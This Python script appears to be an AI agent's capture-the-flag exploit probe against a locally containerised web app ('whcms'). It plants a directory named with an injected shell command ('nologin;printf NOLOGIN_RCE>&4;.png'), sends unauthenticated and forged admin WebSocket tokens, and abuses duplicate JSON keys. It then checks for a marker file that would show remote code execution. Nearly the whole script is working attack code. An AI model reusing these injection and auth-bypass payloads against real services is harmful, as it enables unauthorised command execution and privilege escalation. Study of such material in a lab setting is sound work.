#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
from pathlib import Path
import shutil
import signal
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "unauth_ws_surface_probe"
RUNTIME = OUT / "runtime"
SOCK = OUT / "sock" / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
CLIENT = CHAL / "solve" / "attempt-codex-03" / "inner_ws_client.pl"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-unauth-ws-{os.getpid()}"
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"
PROCESS_NAME = "nologin;printf NOLOGIN_RCE>&4;.png"


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), **kwargs)


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "sock"]:
        (RUNTIME / sub if sub != "sock" else OUT / "sock").mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    seeded = RUNTIME / "uploads" / "whale" / PROCESS_NAME
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_stack(port: int) -> subprocess.Popen[bytes]:
    run(["docker", "rm", "-f", NAME])
    sh = f"""
set -euo pipefail
cp /work/{INNER.relative_to(CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{SOCK.relative_to(CHAL)}
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export WS_SOCKET_PATH=/work/{SOCK.relative_to(CHAL)}
gosu whcms /app/bin/whcms-signer > /work/{(OUT / "signer.stdout").relative_to(CHAL)} 2> /work/{(OUT / "signer.stderr").relative_to(CHAL)} &
gosu whcms /tmp/whws_inner > /work/{(OUT / "inner.stdout").relative_to(CHAL)} 2> /work/{(OUT / "inner.stderr").relative_to(CHAL)} &
gosu whcms /app/bin/whcms-web > /work/{(OUT / "web.stdout").relative_to(CHAL)} 2> /work/{(OUT / "web.stderr").relative_to(CHAL)} &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    deadline = time.time() + 30
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited rc={proc.returncode}")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def frame_text(msg: str, mask: bytes = b"C9x1") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_until_idle(sock: socket.socket, idle=0.35, total=2.0) -> bytes:
    chunks = []
    end = time.time() + total
    quiet = time.time() + idle
    while time.time() < end and time.time() < quiet:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        quiet = time.time() + idle
    return b"".join(chunks)


def decode_ws(buf: bytes):
    rows = []
    i = 0
    while i + 2 <= len(buf):
        b1, b2 = buf[i], buf[i + 1]
        i += 2
        n = b2 & 0x7F
        masked = bool(b2 & 0x80)
        if n == 126:
            if i + 2 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 2], "big")
            i += 2
        elif n == 127:
            if i + 8 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 8], "big")
            i += 8
        mask = b""
        if masked:
            if i + 4 > len(buf):
                break
            mask = buf[i : i + 4]
            i += 4
        if i + n > len(buf):
            break
        payload = buf[i : i + n]
        i += n
        if mask:
            payload = bytes(b ^ mask[j % 4] for j, b in enumerate(payload))
        rows.append({"opcode": b1 & 0xF, "payload": payload.decode("utf-8", "replace")})
    return rows


def web_ws_case(port: int, label: str, target: str, frames: list[str]) -> dict:
    req = (
        f"GET {target} HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(label)}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    row = {"kind": "web", "label": label, "target": target}
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
            s.settimeout(0.25)
            s.sendall(req)
            raw = recv_until_idle(s)
            head, _, rest = raw.partition(b"\r\n\r\n")
            row["status"] = head.split(b"\r\n", 1)[0].decode("utf-8", "replace") if head else ""
            if b" 101 " in b" " + row["status"].encode() + b" ":
                extra = b""
                for frame in frames:
                    s.sendall(frame_text(frame))
                    extra += recv_until_idle(s, idle=0.25, total=1.0)
                row["frames"] = decode_ws(rest + extra)
                row["raw_hex_prefix"] = (rest + extra)[:256].hex()
            else:
                row["body_prefix"] = rest[:512].decode("utf-8", "replace")
    except Exception as exc:
        row["error"] = repr(exc)
    return row


def direct_ws_case(label: str, frames: list[str]) -> dict:
    frames_path = OUT / f"frames_{label}.jsonl"
    frames_path.write_text("\n".join(frames) + "\n")
    sh = (
        f"SOCK_PATH=/work/{SOCK.relative_to(CHAL)} "
        f"FRAMES_JSONL=/work/{frames_path.relative_to(CHAL)} "
        f"perl /work/{CLIENT.relative_to(CHAL)}"
    )
    got = run(["docker", "exec", NAME, "/bin/bash", "-lc", sh], timeout=12)
    events = []
    for line in got.stdout.splitlines():
        try:
            events.append(json.loads(line))
        except json.JSONDecodeError:
            events.append({"kind": "raw", "value": line})
    return {"kind": "direct", "label": label, "returncode": got.returncode, "stderr": got.stderr, "events": events}


def upload_tree():
    base = RUNTIME / "uploads"
    if not base.exists():
        return []
    return sorted(str(p.relative_to(base)) for p in base.rglob("*"))


def main() -> int:
    reset_runtime()
    port = free_port()
    frames = [
        json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
        json.dumps({"type": "message", "text": "no-login-message"}, separators=(",", ":")),
        json.dumps({"type": "auth", "token": ""}, separators=(",", ":")),
        json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
        '{"type":"auth","token":"v1|username=whale|role=admin|exp=9999999999|00"}',
        json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
        '{"type":"message","type":"process","name":"%s"}' % PROCESS_NAME,
    ]
    report = {"before_tree": upload_tree(), "cases": []}
    proc = None
    try:
        proc = start_stack(port)
        report["port"] = port
        report["cases"].append(web_ws_case(port, "web_ws", "/ws", frames))
        report["cases"].append(web_ws_case(port, "web_ws_query", "/ws?debug=1", frames))
        report["cases"].append(web_ws_case(port, "web_ws_absolute", f"http://127.0.0.1:{port}/ws", frames))
        report["cases"].append(direct_ws_case("direct_unauth", frames))
        time.sleep(0.5)
        report["after_tree"] = upload_tree()
        marker = RUNTIME / "uploads" / "whale" / "NOLOGIN_RCE"
        report["nologin_marker_exists"] = marker.exists()
        report["nologin_marker"] = marker.read_text(errors="replace") if marker.exists() else ""
        for name in ["inner.stdout", "inner.stderr", "web.stdout", "web.stderr"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-4000:] if p.exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    payloads = []
    for case in report["cases"]:
        for f in case.get("frames", []):
            payloads.append(f.get("payload", ""))
        for event in case.get("events", []):
            if event.get("kind") == "recv":
                payloads.append(str(event.get("value", "")))
            for recv in event.get("recv", []) if isinstance(event.get("recv"), list) else []:
                if isinstance(recv, dict):
                    payloads.append(str(recv.get("payload", "")))
    summary = {
        "case_count": len(report["cases"]),
        "web_statuses": {c["label"]: c.get("status") for c in report["cases"] if c.get("kind") == "web"},
        "payloads": payloads,
        "has_auth_required": any("auth required" in p for p in payloads),
        "has_auth_ok": any('"auth","ok":true' in p for p in payloads),
        "has_process_ok": any('"process","ok":true' in p for p in payloads),
        "nologin_marker_exists": report["nologin_marker_exists"],
        "before_tree": report["before_tree"],
        "after_tree": report["after_tree"],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
